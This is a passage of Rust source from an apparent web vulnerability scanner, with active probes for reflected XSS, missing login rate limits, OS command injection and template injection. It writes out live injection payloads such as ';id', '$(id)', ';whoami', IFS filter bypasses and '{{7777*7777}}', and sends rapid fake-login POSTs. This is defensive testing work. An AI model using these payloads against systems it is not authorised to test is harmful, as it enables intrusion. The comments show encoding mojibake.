// Ã¢â€â‚¬Ã¢â€â‚¬ Reflected XSS probe Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬

fn build_probe_url(
    base: &Url,
    orig_pairs: &[(String, String)],
    probe_key: &str,
    probe_val: &str,
) -> Url {
    let mut url = base.clone();
    {
        let mut qp = url.query_pairs_mut();
        qp.clear();
        if orig_pairs.is_empty() {
            qp.append_pair(probe_key, probe_val);
        } else {
            for (k, v) in orig_pairs {
                qp.append_pair(k, if k == probe_key { probe_val } else { v });
            }
        }
    }
    url
}

fn append_common_param_cases(
    cases: &mut Vec<ProbeCase>,
    base_url: &Url,
    crawled_urls: &[Url],
    params: &[&str],
    max_route_pages: usize,
    max_params_per_page: usize,
) {
    let mut seen_routes = HashSet::new();
    for url in crawled_urls {
        if cases.len() >= 120 || seen_routes.len() >= max_route_pages {
            break;
        }
        if !is_likely_dynamic_probe_target(url, base_url) {
            continue;
        }
        let mut clean_url = url.clone();
        clean_url.set_query(None);
        clean_url.set_fragment(None);
        if !seen_routes.insert(clean_url.to_string()) {
            continue;
        }
        for param in params.iter().take(max_params_per_page) {
            cases.push((clean_url.clone(), vec![], (*param).to_string()));
        }
    }

    for param in params {
        cases.push((base_url.clone(), vec![], (*param).to_string()));
    }

    dedupe_probe_cases(cases);
}

fn is_likely_dynamic_probe_target(url: &Url, base_url: &Url) -> bool {
    if !same_origin(url, base_url) || !should_crawl_url(url) {
        return false;
    }
    let path = url.path().trim_end_matches('/').to_lowercase();
    if path.is_empty() || path == base_url.path().trim_end_matches('/').to_lowercase() {
        return false;
    }
    if path.contains('.') && !path.ends_with(".php") && !path.ends_with(".aspx") {
        return false;
    }
    let dynamic_words = [
        "api", "search", "find", "query", "filter", "product", "item", "user", "account",
        "profile", "order", "cart", "checkout", "admin", "login", "auth", "callback", "redirect",
        "download", "file", "view", "page", "article", "post", "category",
    ];
    dynamic_words.iter().any(|word| path.contains(word)) || url.query().is_some()
}

fn dedupe_probe_cases(cases: &mut Vec<ProbeCase>) {
    let mut seen = HashSet::new();
    cases.retain(|(url, pairs, key)| {
        let pairs_key = pairs
            .iter()
            .map(|(k, v)| format!("{k}={v}"))
            .collect::<Vec<_>>()
            .join("&");
        seen.insert(format!("{}|{}|{}", url, pairs_key, key))
    });
}

async fn check_reflected_xss(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    form_probes: &[FormProbe],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();
    let nonce = "xss7rs"; // short, unique, unlikely to appear naturally

    // Build test cases: (page_url, orig_pairs, param_to_probe)
    // Crawled URLs with real query params first, then generic params on base URL
    let mut cases: Vec<ProbeCase> = Vec::new();

    for url in crawled_urls {
        let pairs: Vec<(String, String)> = url
            .query_pairs()
            .map(|(k, v)| (k.into_owned(), v.into_owned()))
            .collect();
        for (k, _) in &pairs {
            cases.push((url.clone(), pairs.clone(), k.clone()));
        }
    }

    let common_params = [
        "q",
        "search",
        "query",
        "s",
        "id",
        "name",
        "input",
        "text",
        "msg",
        "message",
        "keyword",
        "term",
        "value",
        "comment",
        "p",
        "title",
        "body",
        "content",
        "description",
        "note",
        "error",
        "redirect",
        "return",
        "next",
        "url",
        "page",
        "ref",
        "from",
        "to",
        "tag",
        "lang",
        "locale",
        "filter",
        "sort",
        "type",
    ];
    append_common_param_cases(&mut cases, base_url, crawled_urls, &common_params, 10, 6);
    cases.truncate(80);

    'outer: for (url, orig_pairs, probe_key) in &cases {
        // Ã¢â€â‚¬Ã¢â€â‚¬ Step 1: confirm reflection with a safe nonce Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        let nonce_val = format!("{nonce}{probe_key}");
        let nonce_url = build_probe_url(url, orig_pairs, probe_key, &nonce_val);

        let Ok(r1) = client.get(nonce_url).send().await else {
            continue;
        };
        let ct = r1
            .headers()
            .get("content-type")
            .and_then(|v| v.to_str().ok())
            .unwrap_or("")
            .to_lowercase();
        let Ok(b1) = r1.bytes().await else { continue };
        let body1 = String::from_utf8_lossy(&b1[..b1.len().min(max_body_bytes)]);

        // Only HTML responses can have XSS
        let body1_lower = body1.to_lowercase();
        let is_html = ct.contains("text/html")
            || (ct.is_empty()
                && (body1_lower.contains("<html") || body1_lower.contains("<!doctype")));
        if !is_html || !body1.contains(nonce_val.as_str()) {
            continue;
        }

        // Ã¢â€â‚¬Ã¢â€â‚¬ Step 2: probe with dangerous chars, check if unescaped Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        let xss_val = format!("{nonce}<\"'>");
        let xss_url = build_probe_url(url, orig_pairs, probe_key, &xss_val);
        let xss_url_str = xss_url.to_string();

        let Ok(r2) = client.get(xss_url).send().await else {
            continue;
        };
        let status2 = r2.status().as_u16();
        let Ok(b2) = r2.bytes().await else { continue };
        let body2 = String::from_utf8_lossy(&b2[..b2.len().min(max_body_bytes)]);

        // Unescaped '<' means HTML injection Ã¢â€ â€™ XSS
        let raw_lt = format!("{nonce}<");
        let safe_lt = format!("{nonce}&lt;");
        if body2.contains(raw_lt.as_str()) && !body2.contains(safe_lt.as_str()) {
            let idx = body2.find(raw_lt.as_str()).unwrap_or(0);
            let start = idx.saturating_sub(60);
            let end = (idx + 100).min(body2.len());
            findings.push(finding(
                rule, url, Some(probe_key.clone()), "active probe",
                format!(
                    "Parameter '{probe_key}' reflects unescaped '<' in HTML Ã¢â‚¬â€ XSS injection likely: ...{}...",
                    sample(&body2[start..end], 200)
                ),
            ));
            if let Some(f) = findings.last_mut() {
                f.evidence_request = Some(format!("GET {xss_url_str}"));
                f.evidence_response = Some(format!("HTTP {status2}\n\n{}", sample(&body2, 1000)));
            }
            break 'outer;
        }

        // Unescaped '"' in an attribute context Ã¢â€ â€™ attribute injection / XSS
        let raw_dq = format!("{nonce}\"");
        if body2.contains(raw_dq.as_str()) {
            let idx = body2.find(raw_dq.as_str()).unwrap_or(0);
            let start = idx.saturating_sub(60);
            let end = (idx + 100).min(body2.len());
            findings.push(finding(
                rule, url, Some(probe_key.clone()), "active probe",
                format!(
                    "Parameter '{probe_key}' reflects unescaped '\"' in attribute context Ã¢â‚¬â€ XSS possible: ...{}...",
                    sample(&body2[start..end], 200)
                ),
            ));
            if let Some(f) = findings.last_mut() {
                f.evidence_request = Some(format!("GET {xss_url_str}"));
                f.evidence_response = Some(format!("HTTP {status2}\n\n{}", sample(&body2, 1000)));
            }
            break 'outer;
        }

        // Ã¢â€â‚¬Ã¢â€â‚¬ Step 3: JS context check Ã¢â‚¬â€ nonce in <script> block without escaping Ã¢â€â‚¬Ã¢â€â‚¬
        // Inject a JS-breaking payload and check if it appears inside script tags
        let js_val = format!("{nonce}'-alert(1)-'");
        let js_url = build_probe_url(url, orig_pairs, probe_key, &js_val);
        let js_url_str = js_url.to_string();
        let Ok(r3) = client.get(js_url).send().await else {
            continue;
        };
        let status3 = r3.status().as_u16();
        let Ok(b3) = r3.bytes().await else { continue };
        let body3 = String::from_utf8_lossy(&b3[..b3.len().min(max_body_bytes)]);

        // Check if our marker appears inside a <script> block
        if let Some(script_start) = body3.to_lowercase().find("<script") {
            let script_area = &body3[script_start..];
            if script_area.contains(nonce)
                && !script_area.contains(&format!("{nonce}\\x27"))
                && !script_area.contains(&format!("{nonce}\\'"))
            {
                let idx = script_area.find(nonce).unwrap_or(0) + script_start;
                let start = idx.saturating_sub(40);
                let end = (idx + 120).min(body3.len());
                findings.push(finding(
                    rule, url, Some(probe_key.clone()), "active probe",
                    format!(
                        "Parameter '{probe_key}' reflects unescaped value inside <script> block Ã¢â‚¬â€ JS injection / XSS: ...{}...",
                        sample(&body3[start..end], 200)
                    ),
                ));
                if let Some(f) = findings.last_mut() {
                    f.evidence_request = Some(format!("GET {js_url_str}"));
                    f.evidence_response =
                        Some(format!("HTTP {status3}\n\n{}", sample(&body3, 1000)));
                }
                break 'outer;
            }
        }
    }

    if findings.is_empty() {
        findings.extend(
            check_reflected_xss_forms(client, form_probes, rule, nonce, max_body_bytes).await,
        );
    }

    findings
}

// Ã¢â€â‚¬Ã¢â€â‚¬ Rate limiting probe Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬

async fn check_reflected_xss_forms(
    client: &Client,
    form_probes: &[FormProbe],
    rule: &Rule,
    nonce: &str,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    'forms: for form in form_probes.iter().take(10) {
        let input_names = form_probe_input_names(form);
        if input_names.is_empty() {
            continue;
        }

        let nonce_val = format!("{nonce}form");
        let params = input_names
            .iter()
            .map(|name| (name.clone(), nonce_val.clone()))
            .collect::<Vec<_>>();
        let Ok((_, body1, _)) = send_form_probe(client, form, &params, max_body_bytes).await else {
            continue;
        };
        let body1_lower = body1.to_lowercase();
        let is_html = body1_lower.contains("<html")
            || body1_lower.contains("<!doctype")
            || body1_lower.contains("<form");
        if !is_html || !body1.contains(&nonce_val) {
            continue;
        }

        let xss_val = format!("{nonce}<\"'>");
        let params = input_names
            .iter()
            .map(|name| (name.clone(), xss_val.clone()))
            .collect::<Vec<_>>();
        let Ok((probe_url, body2, status2)) =
            send_form_probe(client, form, &params, max_body_bytes).await
        else {
            continue;
        };

        let raw_lt = format!("{nonce}<");
        let safe_lt = format!("{nonce}&lt;");
        if body2.contains(&raw_lt) && !body2.contains(&safe_lt) {
            let idx = body2.find(&raw_lt).unwrap_or(0);
            let start = idx.saturating_sub(60);
            let end = (idx + 100).min(body2.len());
            let mut xss_finding = finding(
                rule,
                &probe_url,
                Some(input_names.join(",")),
                "HTML form submission",
                format!(
                    "Form submission reflects unescaped '<' in HTML response: ...{}...",
                    sample(&body2[start..end], 200)
                ),
            );
            xss_finding.evidence_request = Some(format!(
                "{} {probe_url}\n\n{}",
                if form.method.eq_ignore_ascii_case("get") {
                    "GET"
                } else {
                    "POST"
                },
                params
                    .iter()
                    .map(|(k, v)| format!("{k}={v}"))
                    .collect::<Vec<_>>()
                    .join("&")
            ));
            xss_finding.evidence_response =
                Some(format!("HTTP {status2}\n\n{}", sample(&body2, 1000)));
            findings.push(xss_finding);
            break 'forms;
        }
    }

    findings
}

fn form_probe_input_names(form: &FormProbe) -> Vec<String> {
    let mut names = form
        .input_names
        .iter()
        .filter(|name| {
            let lower = name.to_lowercase();
            !is_csrf_token_name(&lower)
                && !lower.contains("password")
                && !lower.contains("passwd")
                && !lower.contains("token")
        })
        .take(6)
        .cloned()
        .collect::<Vec<_>>();
    if names.is_empty() {
        names.push("q".to_string());
    }
    names
}

async fn send_form_probe(
    client: &Client,
    form: &FormProbe,
    params: &[(String, String)],
    max_body_bytes: usize,
) -> Result<(Url, String, u16)> {
    let (url, response) = if form.method.eq_ignore_ascii_case("get") {
        let mut url = form.action_url.clone();
        {
            let mut query = url.query_pairs_mut();
            for (name, value) in params {
                query.append_pair(name, value);
            }
        }
        let response = client.get(url.clone()).send().await?;
        (url, response)
    } else {
        let response = client
            .post(form.action_url.clone())
            .form(params)
            .send()
            .await?;
        (form.action_url.clone(), response)
    };

    let status = response.status().as_u16();
    let bytes = response.bytes().await?;
    let cap = bytes.len().min(max_body_bytes);
    Ok((
        url,
        String::from_utf8_lossy(&bytes[..cap]).to_string(),
        status,
    ))
}
async fn check_rate_limiting(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    let auth_path_keywords = [
        "login", "signin", "auth", "register", "signup", "password", "session", "token", "otp",
        "verify",
    ];
    let probe_paths = [
        "/login",
        "/signin",
        "/auth/login",
        "/api/auth",
        "/api/login",
        "/register",
        "/signup",
        "/api/register",
        "/api/v1/auth",
        "/api/v1/login",
        "/api/v2/login",
        "/forgot-password",
        "/api/password/reset",
        "/api/token",
        "/user/login",
    ];

    let mut seen = HashSet::new();
    let mut targets: Vec<Url> = Vec::new();

    for path in &probe_paths {
        if let Ok(url) = base_url.join(path) {
            if seen.insert(url.to_string()) {
                targets.push(url);
            }
        }
    }
    for url in crawled_urls {
        let path = url.path().to_lowercase();
        if auth_path_keywords.iter().any(|kw| path.contains(kw)) && seen.insert(url.to_string()) {
            targets.push(url.clone());
        }
    }

    'targets: for target in &targets {
        // Quick existence check Ã¢â‚¬â€ skip 404
        let Ok(init) = client.get(target.clone()).send().await else {
            continue;
        };
        if init.status().as_u16() == 404 {
            continue;
        }

        const REQUEST_COUNT: u32 = 12;
        let mut throttled = false;
        let mut last_status = 0u16;
        let mut last_headers = HeaderMap::new();
        let mut last_body = String::new();
        let mut last_payload = String::new();

        for i in 0..REQUEST_COUNT {
            let payload = format!("username=probe_{i}@rulescan.test&password=wrongpass{i}");
            let Ok(resp) = client
                .post(target.clone())
                .header("Content-Type", "application/x-www-form-urlencoded")
                .body(payload.clone())
                .send()
                .await
            else {
                break;
            };
            let status = resp.status().as_u16();
            let headers = resp.headers().clone();
            let has_rl = headers.contains_key("retry-after")
                || headers.contains_key("x-ratelimit-remaining")
                || headers.contains_key("x-rate-limit-remaining")
                || headers.contains_key("ratelimit-remaining");
            let body = response_text(resp, 1000).await;
            last_status = status;
            last_headers = headers;
            last_body = body;
            last_payload = payload;

            if status == 429 || has_rl {
                throttled = true;
                break;
            }
        }

        if !throttled {
            let mut rl_finding = finding(
                rule,
                target,
                None,
                "active probe",
                format!(
                    "No rate limiting after {REQUEST_COUNT} rapid POST requests Ã¢â‚¬â€ \
brute-force attacks on this endpoint may be feasible"
                ),
            );
            // Downgrade from the rule's default: absence of an observable 429/rate-limit
            // header is weaker evidence than a confirmed vulnerability (WAF/CDN-level
            // throttling or silent lockouts can't be seen this way).
            rl_finding.confidence = "medium".to_string();
            set_http_evidence(
                &mut rl_finding,
                "POST",
                target,
                Some(&last_payload),
                last_status,
                &last_headers,
                &last_body,
            );
            findings.push(rl_finding);
            break 'targets;
        }
    }

    findings
}

// Ã¢â€â‚¬Ã¢â€â‚¬ OS Command injection probe Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬

async fn check_cmd_injection(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    // Echo marker: unique string only present if command executes
    let marker = "rs7ci9x";
    let echo_payloads: &[(&str, &str)] = &[
        // Ã¢â€â‚¬Ã¢â€â‚¬ Unix shell metacharacters Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        (&format!(";echo {marker}"), "semicolon"),
        (&format!("|echo {marker}"), "pipe"),
        (&format!("||echo {marker}"), "or"),
        (&format!("&&echo {marker}"), "and"),
        (&format!("`echo {marker}`"), "backtick"),
        (&format!("$(echo {marker})"), "subshell"),
        (&format!("& echo {marker} &"), "bg-fork"),
        (&format!("%0aecho%20{marker}"), "newline-encoded"),
        (&format!("%0d%0aecho%20{marker}"), "crlf-encoded"),
        (&format!("';echo {marker};'"), "single-quote-break"),
        (&format!("\";echo {marker};\""), "double-quote-break"),
        // Ã¢â€â‚¬Ã¢â€â‚¬ Windows cmd.exe Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        (&format!("& echo {marker}"), "win-amp"),
        (&format!("|echo {marker}"), "win-pipe"),
        (&format!("&& echo {marker}"), "win-and"),
        (&format!("\r\necho {marker}"), "win-crlf"),
        // Ã¢â€â‚¬Ã¢â€â‚¬ IFS / whitespace bypasses Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        (&format!(";${{IFS}}echo${{IFS}}{marker}"), "ifs-bypass"),
        (
            &format!(";{marker}=${{IFS}};echo${{IFS}}rs7ci9x"),
            "ifs-var",
        ),
    ];
    // id-output: check for `id` command output patterns
    let id_payloads: &[(&str, &str)] = &[
        (";id", "semicolon"),
        ("|id", "pipe"),
        ("&&id", "and"),
        ("||id", "or"),
        ("$(id)", "subshell"),
        ("`id`", "backtick"),
        (";whoami", "whoami-unix"),
        ("& whoami", "whoami-win"),
        ("%0aid", "newline-id"),
    ];
    let id_sigs: &[&str] = &[
        "uid=0(",  // root
        "uid=33(", // www-data (debian)
        "uid=48(", // apache (rhel)
        "uid=65534(",
        "uid=99(", // nobody variants
        "uid=1000(",
        "uid=1001(",
        "uid=1002(", // first regular users
        "gid=",
        "www-data",
        "nobody",
        "root",
        // Windows whoami output
        "nt authority\\system",
        "nt authority\\network service",
        "iis apppool\\",
    ];

    let cmd_param_names = [
        "cmd", "exec", "command", "ping", "host", "ip", "domain", "filename", "file", "path",
        "dir", "query", "q", "search", "input", "data", "name", "url", "addr",
    ];

    let mut cases: Vec<ProbeCase> = Vec::new();
    for url in crawled_urls {
        let pairs: Vec<(String, String)> = url
            .query_pairs()
            .map(|(k, v)| (k.into_owned(), v.into_owned()))
            .collect();
        for (k, _) in &pairs {
            if cmd_param_names.iter().any(|p| k.to_lowercase().contains(p)) {
                cases.push((url.clone(), pairs.clone(), k.clone()));
            }
        }
    }
    for param in &cmd_param_names {
        cases.push((base_url.clone(), vec![], (*param).to_string()));
    }

    'outer: for (url, orig_pairs, probe_key) in &cases {
        // Baseline must NOT already contain our markers before injection
        let Ok(bl) = client.get(url.clone()).send().await else {
            continue;
        };
        let Ok(bl_bytes) = bl.bytes().await else {
            continue;
        };
        let baseline =
            String::from_utf8_lossy(&bl_bytes[..bl_bytes.len().min(max_body_bytes)]).to_lowercase();
        if baseline.contains(marker) || id_sigs.iter().any(|s| baseline.contains(s)) {
            continue;
        }

        // Echo marker probes
        for (payload, _kind) in echo_payloads {
            let probe_url = build_probe_url(url, orig_pairs, probe_key, payload);
            let Ok(resp) = client.get(probe_url.clone()).send().await else {
                continue;
            };
            let status = resp.status().as_u16();
            let Ok(bytes) = resp.bytes().await else {
                continue;
            };
            let body = String::from_utf8_lossy(&bytes[..bytes.len().min(max_body_bytes)]);
            if body.contains(marker) {
                let idx = body.find(marker).unwrap_or(0);
                let start = idx.saturating_sub(30);
                let end = (idx + 60).min(body.len());
                findings.push(finding(
                    rule, &probe_url, Some(probe_key.clone()), "active probe",
                    format!("OS command injection: payload '{payload}' Ã¢â€ â€™ echo marker appeared in response: ...{}...", sample(&body[start..end], 160)),
                ));
                if let Some(f) = findings.last_mut() {
                    f.evidence_request = Some(format!("GET {probe_url}"));
                    f.evidence_response = Some(format!("HTTP {status}\n\n{}", sample(&body, 1000)));
                }
                break 'outer;
            }
        }

        // id / whoami output probes
        for (payload, _kind) in id_payloads {
            let probe_url = build_probe_url(url, orig_pairs, probe_key, payload);
            let Ok(resp) = client.get(probe_url.clone()).send().await else {
                continue;
            };
            let status = resp.status().as_u16();
            let Ok(bytes) = resp.bytes().await else {
                continue;
            };
            let body =
                String::from_utf8_lossy(&bytes[..bytes.len().min(max_body_bytes)]).to_lowercase();
            for sig in id_sigs {
                if body.contains(sig) {
                    let idx = body.find(sig).unwrap_or(0);
                    let start = idx.saturating_sub(20);
                    let end = (idx + 80).min(body.len());
                    findings.push(finding(
                        rule, &probe_url, Some(probe_key.clone()), "active probe",
                        format!("OS command injection: id/whoami signature '{sig}' found with '{payload}': ...{}...", sample(&body[start..end], 160)),
                    ));
                    if let Some(f) = findings.last_mut() {
                        f.evidence_request = Some(format!("GET {probe_url}"));
                        f.evidence_response =
                            Some(format!("HTTP {status}\n\n{}", sample(&body, 1000)));
                    }
                    break 'outer;
                }
            }
        }
    }

    findings
}

// Ã¢â€â‚¬Ã¢â€â‚¬ SSTI probe Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬

async fn check_ssti(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    // 7777*7777 = 60485929 Ã¢â‚¬â€ very unlikely to appear naturally
    let probe_result = "60485929";
    let payloads: &[&str] = &[
        "{{7777*7777}}",    // Jinja2, Twig, Nunjucks, Pebble
        "${7777*7777}",     // Freemarker, Spring EL, Groovy
        "#{7777*7777}",     // Ruby ERB
        "*{7777*7777}",     // Thymeleaf (selection variable)
        "@(7777*7777)",     // Razor (ASP.NET)
        "<%= 7777*7777 %>", // ERB, EJS
        "${{7777*7777}}",   // Jinja2 alternative
        "{{7777*'7777'}}",  // Twig string arithmetic
    ];

    let mut cases: Vec<ProbeCase> = Vec::new();
    for url in crawled_urls {
        let pairs: Vec<(String, String)> = url
            .query_pairs()
            .map(|(k, v)| (k.into_owned(), v.into_owned()))
            .collect();
        for (k, _) in &pairs {
            cases.push((url.clone(), pairs.clone(), k.clone()));
        }
    }
    let common_params = [
        "q", "search", "template", "name", "msg", "input", "text", "content", "page", "query",
        "lang",
    ];
    append_common_param_cases(&mut cases, base_url, crawled_urls, &common_params, 8, 5);
    cases.truncate(40);

    'outer: for (url, orig_pairs, probe_key) in &cases {
        // Baseline must not already contain the result
        let Ok(bl) = client.get(url.clone()).send().await else {
            continue;
        };
        let Ok(bl_bytes) = bl.bytes().await else {
            continue;
        };
        let baseline = String::from_utf8_lossy(&bl_bytes[..bl_bytes.len().min(max_body_bytes)]);
        if baseline.contains(probe_result) {
            continue;
        }

        for payload in payloads {
            let probe_url = build_probe_url(url, orig_pairs, probe_key, payload);
            let Ok(resp) = client.get(probe_url.clone()).send().await else {
                continue;
            };
            let status = resp.status().as_u16();
            let Ok(bytes) = resp.bytes().await else {
                continue;
            };
